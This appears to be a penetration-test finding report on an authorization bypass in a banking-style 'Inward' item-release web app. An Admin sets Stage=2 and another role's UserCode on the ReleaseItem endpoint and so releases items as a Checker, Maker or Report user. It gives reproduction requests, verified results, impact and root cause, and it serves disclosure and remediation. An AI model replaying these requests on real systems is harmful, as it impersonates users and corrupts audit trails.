# CAND-21 — Cross-Role ItemRelease: Admin Uses Checker/Maker/Report UserCode

**Severity:** High | **Class:** Authorization Bypass / Cross-Role Release | **Status:** CONFIRMED  
**Validation:** `state/validations/CAND-21.json` | **Oracle:** `deterministic_diff`

---

## Summary
Admin can release items using **Stage=2 (Release)** with **UserCode of other roles** (Checker, Maker, Report). The `ReleaseItem` endpoint accepts any UserCode from the dropdown regardless of the authenticated user's role, completely bypassing the item assignment workflow.

---

## Affected Endpoint
| Endpoint | Parameters | Vulnerability |
|----------|------------|---------------|
| `POST /Inward/Inward/ReleaseItem` | `Stage=2`, `UserCode=<any>` | Accepts any UserCode from dropdown |

---

## Proof of Concept

### Steps to Reproduce

```bash
# 1. Login as Admin (C57709)
# 2. Stamp ItemRelease page
POST /Masters/Master/SetNavigationStamp
menuUrl=~/Inward/Inward/ItemRelease

# 3. Release with Stage=2 + Checker UserCode
POST /Inward/Inward/ReleaseItem
itemId=24168&Stage=2&UserCode=C57492&__RequestVerificationToken=<token>
# → SUCCESS (Admin impersonating Checker)

# 4. Release with Stage=2 + Report UserCode
POST /Inward/Inward/ReleaseItem
itemId=24169&Stage=2&UserCode=C54369&__RequestVerificationToken=<token>
# → SUCCESS (Admin impersonating Report)

# 5. Release with Stage=2 + Maker UserCode
POST /Inward/Inward/ReleaseItem
itemId=24170&Stage=2&UserCode=52041&__RequestVerificationToken=<token>
# → SUCCESS (Admin impersonating Maker)
```

### Verified Cross-Role Releases
| Stage | UserCode | Target Role | Result |
|-------|----------|-------------|--------|
| 2 | C57492 | Checker | ✅ Released |
| 2 | C54369 | Report | ✅ Released |
| 2 | 52041 | Maker | ✅ Released |
| 2 | 52555 | Maker | ✅ Released |
| 2 | 05174 | Maker | ✅ Released |

---

## Impact
- **Impersonation** — Admin releases items as Checker/Maker/Report
- **Workflow bypass** — Item assignment workflow completely bypassed
- **Audit trail corruption** — Release records show wrong user
- **No accountability** — Cannot determine who actually released item

---

## Root Cause
No validation that:
- `UserCode` matches authenticated session user
- `Stage` is appropriate for authenticated user's role
- Item is assigned to the releasing user

---

## Evidence Files
- `recon/cp_cross_role_release.py` — cross-role test results
- `state/validations/CAND-21.json` — validation record